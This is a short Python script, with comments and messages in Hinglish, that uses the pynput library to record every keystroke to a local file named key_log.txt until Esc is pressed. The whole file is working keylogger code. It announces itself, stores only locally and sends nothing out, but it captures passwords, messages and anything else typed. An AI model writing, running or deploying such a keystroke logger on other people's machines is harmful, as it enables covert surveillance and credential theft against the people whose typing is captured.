
from pynput import keyboard

log_file = "key_log.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(f"{key.char}")
            f.flush()  # Ye line turant save karti hai
            
    except AttributeError:
        with open(log_file, "a") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            else:
                f.write(f" [{key}] ")
            f.flush()

def on_release(key):
    if key == keyboard.Key.esc:
        print("\nKeylogger band ho gaya.")
        return False

print("Keylogger chalu ho gaya hai. Band karne ke liye 'Esc' dabayein.")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
